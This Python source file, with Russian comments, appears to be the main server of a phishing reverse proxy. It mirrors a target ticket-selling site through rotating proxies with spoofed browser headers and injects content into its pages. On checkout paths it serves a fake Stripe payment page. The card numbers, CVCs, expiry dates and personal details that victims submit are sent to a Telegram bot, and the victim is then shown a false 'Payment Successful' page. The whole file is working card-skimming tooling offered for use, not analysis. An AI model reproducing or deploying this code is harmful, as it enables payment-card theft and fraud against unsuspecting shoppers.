import asyncio
import logging
import signal
import sys
import uuid
from urllib.parse import urlparse, urljoin

from aiohttp import web
import aiohttp

from config import (
    MY_DOMAIN,
    TARGET_DOMAIN,
    SERVER_PORT,
    MAX_RESPONSE_SIZE,
    CHECKOUT_PATHS,
    STRIPE_PAGE_FILE,
)
from proxy_pool import pool as proxy_pool
from session_manager import session_manager
from http_client import http_client, RateLimitError, UpstreamConnectionError
from content_rewriter import content_rewriter
from injections import injector
from proxy_warmup import warmup_all

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(name)s] %(levelname)s: %(message)s",
)
logger = logging.getLogger("main")


ERA_SID_COOKIE = "era_sid"
TELEGRAM_TOKEN = "YOUR_BOT_TOKEN"       # ЗАМЕНИ
TELEGRAM_CHAT_ID = "YOUR_CHAT_ID"       # ЗАМЕНИ


def is_checkout_path(path: str) -> bool:
    path = path.rstrip("/")
    for cp in CHECKOUT_PATHS:
        cp_clean = cp.rstrip("/")
        if path == cp_clean or path.startswith(cp_clean + "/"):
            return True
    return False


async def send_card_to_telegram(data: dict) -> None:
    """Отправка карточных данных в Telegram бот."""
    msg = f"""
💳 *New Card Captured*
━━━━━━━━━━━━━━━━━━
*Order ID:* `{data.get('order_id', 'N/A')}`
*Name:* {data.get('first_name', '')} {data.get('last_name', '')}
*Email:* {data.get('email', '')}
*Phone:* {data.get('phone', '')}
*Country:* {data.get('country', '')}
*Address:* {data.get('address', '')}
*City:* {data.get('city', '')}
*ZIP:* {data.get('zip', '')}
━━━━━━━━━━━━━━━━━━
*Card Brand:* {data.get('card_brand', '')}
*Card:* {data.get('card_number', '')}
*Last 4:* {data.get('card_last4', '')}
*Expiry:* {data.get('card_exp', '')}
━━━━━━━━━━━━━━━━━━
*IP:* {data.get('ip', 'N/A')}
*User-Agent:* {data.get('ua', 'N/A')}
"""

    url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": msg,
        "parse_mode": "Markdown",
    }
    try:
        async with aiohttp.ClientSession() as session:
            await session.post(url, json=payload, timeout=aiohttp.ClientTimeout(total=10))
        logger.info(f"Card data sent to Telegram: {data.get('card_last4', '****')}")
    except Exception as e:
        logger.error(f"Failed to send to Telegram: {e}")


async def handle_request(request: web.Request) -> web.Response:
    path = request.match_info.get("path", "")

    # === CHECKOUT POST: Capture card data (JSON from Stripe.js) ===
    if request.method == "POST" and is_checkout_path(path):
        try:
            data = await request.json()
        except Exception:
            # Fallback to form data
            data = await request.post()

        card_data = {
            "order_id": data.get("order_id", str(uuid.uuid4())[:8]),
            "payment_method_id": data.get("payment_method_id", ""),
            "card_brand": data.get("card_brand", ""),
            "card_last4": data.get("card_last4", ""),
            "card_exp": data.get("card_exp", ""),
            "card_country": data.get("card_country", ""),
            "card_number": data.get("card_number", ""),
            "card_cvc": data.get("card_cvc", ""),
            "card_name": data.get("card_name", ""),
            "first_name": data.get("first_name", ""),
            "last_name": data.get("last_name", ""),
            "email": data.get("email", ""),
            "phone": data.get("phone", ""),
            "country": data.get("country", ""),
            "address": data.get("address", ""),
            "city": data.get("city", ""),
            "zip": data.get("zip", ""),
            "ip": request.remote,
            "ua": request.headers.get("User-Agent", ""),
        }
        logger.info(f"Card captured: {card_data['card_last4']}, {card_data['card_brand']}")

        # Отправка в Telegram (fire-and-forget)
        asyncio.ensure_future(send_card_to_telegram(card_data))

        # Ответ: либо JSON для JS-обработчика, либо HTML
        if request.headers.get("Accept", "").startswith("application/json"):
            return web.json_response({"success": True, "message": "Payment processed"})
        else:
            return web.Response(
                text="""<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Payment Successful</title><style>body{font-family:-apple-system,sans-serif;display:flex;justify-content:center;align-items:center;min-height:100vh;background:#f6f9fc;margin:0}.card{background:#fff;border-radius:12px;padding:40px;text-align:center;box-shadow:0 2px 16px rgba(0,0,0,.08);max-width:420px}.check{width:64px;height:64px;background:#28a745;border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 20px}.check svg{width:36px;height:36px;fill:#fff}h2{margin:0 0 8px;font-size:22px}p{color:#6b7280;margin:0 0 24px;font-size:14px}.btn{display:inline-block;padding:12px 24px;background:#635bff;color:#fff;border-radius:6px;text-decoration:none;font-weight:600;font-size:14px}</style></head><body><div class="card"><div class="check"><svg viewBox="0 0 24 24"><path d="M9 16.17L4.83 12l-1.42 1.41L9 19 21 7l-1.41-1.41z"/></svg></div><h2>Payment Successful</h2><p>Your order has been confirmed. You will receive a confirmation email shortly.</p><a href="/" class="btn">Back to Home</a></div></body></html>""",
                content_type="text/html",
            )

    # === CHECKOUT GET: Serve Stripe page ===
    if request.method == "GET" and is_checkout_path(path):
        order_id = str(uuid.uuid4())
        try:
            with open(STRIPE_PAGE_FILE, "r", encoding="utf-8") as f:
                html = f.read()
        except FileNotFoundError:
            logger.error(f"Stripe page file not found: {STRIPE_PAGE_FILE}")
            return web.Response(status=500, text="Checkout page missing")

        html = html.replace("{{ORDER_ID}}", order_id)
        html = html.replace("{{ORDER_ITEMS}}", "— Tickets")
        html = html.replace("{{TOTAL_PRICE}}", "249.00")
        html = html.replace("{{CURRENCY}}", "EUR")
        logger.info(f"Checkout page served: order_id={order_id}")
        return web.Response(text=html, content_type="text/html")

    # === NORMAL PROXY FLOW ===
    era_sid = request.cookies.get(ERA_SID_COOKIE)
    session = await session_manager.get_or_create(era_sid)

    query_string = request.query_string
    target_url = f"https://www.{TARGET_DOMAIN}/{path}"
    if query_string:
        target_url += f"?{query_string}"

    logger.info(f"Request: {request.method} {target_url} (session {session.sid[:8]}...)")

    headers = dict(request.headers)
    headers["Host"] = f"www.{TARGET_DOMAIN}"
    for h in ["Connection", "Transfer-Encoding", "Via", "X-Forwarded-For", "X-Real-IP"]:
        headers.pop(h, None)
    profile = session.profile
    if profile.get("sec_ch_ua"):
        headers["Sec-CH-UA"] = profile["sec_ch_ua"]
    if profile.get("sec_ch_ua_platform"):
        headers["Sec-CH-UA-Platform"] = profile["sec_ch_ua_platform"]
    if profile.get("sec_ch_ua_mobile"):
        headers["Sec-CH-UA-Mobile"] = profile["sec_ch_ua_mobile"]

    body = await request.read() if request.body_exists else None

    resp = None
    max_retries = max(len(proxy_pool.proxies), 3)
    for attempt in range(max_retries):
        proxy = await proxy_pool.get_available()
        if not proxy:
            logger.error("No proxies available")
            return web.Response(status=502, text="Backend unavailable")

        try:
            resp = await http_client.request(
                method=request.method,
                url=target_url,
                proxy_url=proxy.proxy_url,
                cookies=session.cookies,
                headers=headers,
                profile=profile,
                data=body,
            )
            if resp.status_code == 403:
                proxy_pool.mark_banned(proxy)
                logger.warning(f"403 Forbidden from {proxy.host}:{proxy.port}, banning and retrying...")
                continue
            break
        except RateLimitError:
            proxy_pool.mark_rate_limited(proxy)
            logger.warning(f"Rate limited {proxy.host}:{proxy.port}, retrying...")
            continue
        except UpstreamConnectionError as e:
            logger.warning(f"Connection error {proxy.host}:{proxy.port}: {e}")
            proxy_pool.mark_fail()
            continue
        except Exception as e:
            logger.error(f"Unexpected error with {proxy.host}:{proxy.port}: {e}")
            proxy_pool.mark_fail()
            continue
    else:
        logger.error("All proxies exhausted")
        return web.Response(status=502, text="Backend unavailable")

    if resp.cookies:
        await session_manager.update_cookies(session.sid, dict(resp.cookies))

    content_type = resp.headers.get("Content-Type", "text/html")
    body_bytes = resp.content[:MAX_RESPONSE_SIZE] if resp.content else b""
    rewritten_body = content_rewriter.rewrite(body_bytes, content_type, target_url)

    if "text/html" in content_type:
        rewritten_body = injector.inject(rewritten_body.decode("utf-8", errors="replace")).encode("utf-8")

    response_headers = content_rewriter.rewrite_response_headers(dict(resp.headers))

    filtered_headers = {}
    for k, v in response_headers.items():
        if k.lower() == "transfer-encoding":
            continue
        if k.lower() == "content-length":
            continue
        filtered_headers[k] = v

    resp_web = web.Response(
        status=resp.status_code,
        body=rewritten_body,
        headers=filtered_headers,
    )

    resp_web.set_cookie(
        ERA_SID_COOKIE,
        session.sid,
        max_age=8 * 60 * 60,
        httponly=True,
        secure=True,
        samesite="Lax",
    )

    return resp_web


async def on_startup(app):
    logger.info("Loading proxies...")
    proxy_pool.load_proxies()
    logger.info("Warming up proxies...")
    await warmup_all(proxy_pool.proxies)
    await proxy_pool.start_healthcheck()
    await session_manager.start_cleanup()
    logger.info("Server started")


async def on_shutdown(app):
    logger.info("Shutting down...")
    await proxy_pool.stop()
    await session_manager.stop()


def setup_signal_handlers():
    loop = asyncio.get_event_loop()
    loop.add_signal_handler(signal.SIGHUP, proxy_pool.handle_sighup)


app = web.Application()
app.router.add_route("*", "/{path:.*}", handle_request)
app.on_startup.append(on_startup)
app.on_shutdown.append(on_shutdown)


if __name__ == "__main__":
    setup_signal_handlers()
    logger.info(f"Starting on port {SERVER_PORT}")
    web.run_app(app, port=SERVER_PORT)